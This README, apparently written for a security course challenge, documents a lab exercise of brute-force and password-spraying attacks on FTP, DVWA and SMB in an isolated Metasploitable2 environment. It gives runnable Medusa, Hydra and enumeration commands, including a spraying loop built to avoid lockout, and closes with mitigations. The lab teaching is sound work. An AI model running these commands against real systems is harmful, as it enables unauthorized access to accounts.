# 🛡️ Simulação de Ataques de Força Bruta com Medusa (Kali Linux + Metasploitable2 + DVWA)

Projeto prático desenvolvido como desafio de código da **Digital Innovation One (DIO)**, com o objetivo de simular ataques de força bruta em um ambiente **controlado e isolado**, exercitando conceitos de pentest, auditoria de senhas e medidas de mitigação.

> ⚠️ **Aviso legal e ético**
> Todos os testes aqui documentados foram realizados **exclusivamente em laboratório próprio, isolado em rede host-only (sem acesso à internet ou a redes de terceiros)**, utilizando máquinas intencionalmente vulneráveis (Metasploitable2, DVWA). **Nunca** execute ataques de força bruta contra sistemas que não sejam seus ou sem autorização explícita por escrito. Isso é crime previsto na Lei nº 12.737/2012 (Lei Carolina Dieckmann) e no Marco Civil da Internet, além de legislações equivalentes em outros países.

---

## 📑 Sumário

- [Objetivos](#-objetivos)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [Topologia de Rede](#-topologia-de-rede)
- [Ferramentas Utilizadas](#-ferramentas-utilizadas)
- [Fase 1 – Reconhecimento](#-fase-1--reconhecimento)
- [Fase 2 – Força Bruta em FTP](#-fase-2--força-bruta-em-ftp-vsftpd)
- [Fase 3 – Automação de Login no DVWA](#-fase-3--automação-de-tentativas-no-dvwa-brute-force)
- [Fase 4 – Password Spraying em SMB](#-fase-4--password-spraying-em-smb)
- [Wordlists Utilizadas](#-wordlists-utilizadas)
- [Resultados Obtidos](#-resultados-obtidos)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Lições Aprendidas](#-lições-aprendidas)
- [Referências](#-referências)

---

## 🎯 Objetivos

- Compreender na prática como funcionam ataques de força bruta (*brute force*) e *password spraying* contra diferentes serviços (FTP, aplicação Web e SMB).
- Utilizar o **Kali Linux** e a ferramenta **Medusa** para auditoria de segurança em ambiente controlado.
- Praticar reconhecimento de serviços com **Nmap** antes de qualquer ataque.
- Documentar todo o processo técnico de forma clara, reprodutível e estruturada.
- Propor e entender medidas de mitigação reais aplicáveis em ambientes corporativos.

---

## 🧪 Ambiente de Laboratório

| Máquina | Função | IP (exemplo) | Rede |
|---|---|---|---|
| Kali Linux | Atacante / Auditor | 192.168.56.10 | Host-only (VirtualBox) |
| Metasploitable2 | Alvo (FTP, SMB, serviços vulneráveis) | 192.168.56.20 | Host-only (VirtualBox) |
| DVWA (pode rodar na própria Metasploitable2 ou em VM/Docker separado) | Alvo (formulário Web de login) | 192.168.56.20 ou 192.168.56.30 | Host-only (VirtualBox) |

### Configuração da rede (VirtualBox)

1. Criar uma **Rede Interna / Host-Only Network** no VirtualBox (`Arquivo > Gerenciador de Rede Host-only`).
2. Configurar as placas de rede das VMs Kali e Metasploitable2 para o modo **Host-only Adapter**, usando a mesma rede criada.
3. Validar a conectividade entre as VMs:

```bash
# No Kali
ping -c 4 192.168.56.20
```

4. Confirmar que **nenhuma das VMs** possui rota para a internet durante os testes de ataque (ambiente isolado = sem riscos colaterais).

---

## 🗺️ Topologia de Rede

```
 ┌───────────────────────┐        Rede Host-only        ┌───────────────────────┐
 │       Kali Linux       │◄────────192.168.56.0/24─────►│   Metasploitable2 /   │
 │   (Atacante/Auditor)   │                               │   DVWA (Alvo)         │
 │   192.168.56.10         │                               │   192.168.56.20        │
 └───────────────────────┘                               └───────────────────────┘
```

---

## 🧰 Ferramentas Utilizadas

- **Kali Linux** – distribuição voltada a testes de segurança.
- **Medusa** – ferramenta de força bruta paralela para múltiplos serviços (FTP, SSH, SMB, HTTP, etc).
- **Nmap** – varredura e enumeração de portas/serviços.
- **enum4linux** – enumeração de usuários e compartilhamentos SMB.
- **DVWA (Damn Vulnerable Web Application)** – aplicação web propositalmente vulnerável, usada no nível de segurança "low" para o módulo *Brute Force*.
- **Metasploitable2** – VM Linux intencionalmente vulnerável, usada como alvo de FTP e SMB.

---

## 🔍 Fase 1 – Reconhecimento

Antes de qualquer ataque, mapeamos os serviços ativos no alvo:

```bash
nmap -sV -p- 192.168.56.20
```

Saída esperada (resumo):

```
21/tcp   open  ftp      vsftpd 2.3.4
22/tcp   open  ssh      OpenSSH 4.7p1
80/tcp   open  http     Apache httpd 2.2.8
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
```

Esse levantamento define quais serviços serão alvo das próximas fases: **FTP (21)**, **HTTP/DVWA (80)** e **SMB (139/445)**.

---

## 🔓 Fase 2 – Força Bruta em FTP (vsftpd)

O Metasploitable2 expõe um serviço FTP vulnerável (vsftpd 2.3.4), ideal para simular um ataque de força bruta clássico com usuário e senha.

### Comando Medusa

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

| Parâmetro | Significado |
|---|---|
| `-h` | Host alvo |
| `-U` | Arquivo de usuários (wordlist) |
| `-P` | Arquivo de senhas (wordlist) |
| `-M ftp` | Módulo do serviço (FTP) |
| `-t 4` | Número de threads paralelas |

### Validação do acesso obtido

Após o Medusa reportar uma combinação válida (`ACCOUNT FOUND`), validamos manualmente:

```bash
ftp 192.168.56.20
# usuário e senha encontrados no ataque
```

---

## 🌐 Fase 3 – Automação de tentativas no DVWA (Brute Force)

O módulo **Brute Force** do DVWA (nível de segurança **low**) permite múltiplas tentativas de login sem bloqueio, simulando um formulário web vulnerável.

### Passos

1. Acessar o DVWA em `http://192.168.56.20/dvwa/login.php` e logar com as credenciais padrão (`admin` / `password`).
2. Ajustar o **DVWA Security Level** para `low` em *DVWA Security*.
3. Navegar até o módulo **Brute Force** e capturar a requisição GET feita pelo formulário (usando o Burp Suite, ou inspecionando a URL diretamente).

A requisição tem o formato:

```
GET /dvwa/vulnerabilities/brute/?username=admin&password=SENHA&Login=Login
```

### Comando Medusa (módulo HTTP GET)

```bash
medusa -h 192.168.56.20 -u admin -P wordlists/senhas.txt \
  -M http -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -T 10
```

> 💡 Como o módulo HTTP do Medusa pode variar conforme a versão, uma alternativa muito usada nesse cenário é o **Hydra**, com sintaxe de formulário mais direta:
> ```bash
> hydra -l admin -P wordlists/senhas.txt 192.168.56.20 \
>   http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect" \
>   -c "security=low; PHPSESSID=<sessao_valida>"
> ```
> Documentar as duas abordagens demonstra entendimento de automação de login em formulários web, independentemente da ferramenta específica.

### Validação

Login manual no DVWA com a credencial encontrada, confirmando acesso autenticado à aplicação.

---

## 🗃️ Fase 4 – Password Spraying em SMB

Diferente do brute force tradicional (muitas senhas para um usuário), o **password spraying** testa **poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta.

### Enumeração de usuários (SMB)

```bash
enum4linux -U 192.168.56.20
```

Essa etapa gera a lista `wordlists/usuarios_smb.txt` com os nomes de usuários válidos encontrados no servidor Samba.

### Ataque com Medusa

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "senha123" -M smbnt
```

Ou, para testar uma pequena lista de senhas comuns contra todos os usuários (spraying real):

```bash
for senha in $(cat wordlists/senhas_comuns.txt); do
  medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "$senha" -M smbnt
  sleep 5   # evita lockout e simula comportamento "stealth"
done
```

### Validação

```bash
smbclient -L 192.168.56.20 -U usuario%senha
```

---

## 📂 Wordlists Utilizadas

Disponíveis na pasta [`/wordlists`](./wordlists):

- `usuarios.txt` – usuários comuns de teste (ex.: admin, msfadmin, user, root).
- `senhas.txt` – senhas fracas/comuns usadas em testes de FTP e DVWA.
- `usuarios_smb.txt` – usuários enumerados via `enum4linux` no serviço SMB.
- `senhas_comuns.txt` – pequena lista usada no cenário de password spraying.

> As wordlists aqui são propositalmente pequenas e simples, criadas apenas para fins didáticos em ambiente de laboratório.

---

## ✅ Resultados Obtidos

| Serviço | Ferramenta | Usuário encontrado | Observações |
|---|---|---|---|
| FTP (vsftpd 2.3.4) | Medusa | `msfadmin` | Credencial fraca, sem limite de tentativas |
| DVWA (Brute Force - low) | Medusa / Hydra | `admin` | Formulário sem CAPTCHA, token CSRF ou rate limiting |
| SMB (Samba) | enum4linux + Medusa | usuários enumerados | Enumeração de usuários facilitada por configuração padrão |

*(Preencha esta tabela com os dados reais obtidos na sua execução do laboratório.)*

A pasta [`/images`](./images) está reservada para as capturas de tela do laboratório (saídas do Nmap/Medusa, enumeração SMB e login DVWA). Se você executar o laboratório, adicione suas evidências nessa pasta e referencie-as aqui.

---

## 🛡️ Medidas de Mitigação

### Para FTP
- Desabilitar autenticação anônima e usar autenticação forte (chaves, 2FA quando possível).
- Implementar bloqueio de conta/IP após N tentativas (fail2ban).
- Preferir SFTP/FTPS em vez de FTP puro (sem criptografia).

### Para aplicações Web (DVWA e afins)
- Implementar **CAPTCHA** após poucas tentativas falhas.
- Adicionar **rate limiting** e bloqueio temporário de IP/conta.
- Usar **tokens CSRF** e invalidar sessões antigas.
- Registrar e alertar tentativas de login suspeitas (SIEM/logs).
- Aplicar política de senhas fortes e MFA.

### Para SMB
- Desabilitar enumeração anônima de usuários (`RestrictAnonymous`).
- Usar políticas de bloqueio de conta (lockout) após tentativas falhas.
- Segmentar a rede e restringir exposição do SMB à internet.
- Monitorar eventos de autenticação (Windows Event ID 4625, logs do Samba).

### Boas práticas gerais
- Autenticação multifator (MFA) sempre que possível.
- Gerenciadores de senha e políticas de senha forte.
- Monitoramento contínuo (IDS/IPS) e alertas de tentativas repetidas.
- Testes de segurança periódicos (pentest/red team) em ambiente autorizado.

---

## 📘 Lições Aprendidas

- Serviços antigos e mal configurados (como o vsftpd 2.3.4 do Metasploitable2) seguem sendo vetores reais de ataque em ambientes corporativos legados.
- Formulários web sem proteção básica (CAPTCHA, rate limiting, CSRF) são extremamente vulneráveis a automação de login.
- Password spraying é mais furtivo que brute force tradicional, dificultando detecção baseada apenas em contagem de tentativas por usuário.
- Reconhecimento prévio (Nmap) é essencial para direcionar o ataque ao serviço correto e evitar ruído desnecessário.
- Documentar cada etapa (comandos, parâmetros, evidências) é tão importante quanto a execução técnica em si.

---

## 📚 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- Material da DIO – "Criando um Ataque Brute Force de senhas com Medusa e Kali Linux"

---

## 👤 Autor

Projeto desenvolvido por **Rafael (Rafinhamsz)** como parte do desafio de código da trilha de Segurança da Informação da **Digital Innovation One (DIO)**.

🔗 [GitHub](https://github.com/Rafinhamsz) • [Repositório do projeto](https://github.com/Rafinhamsz/dio-brute-force-medusa)
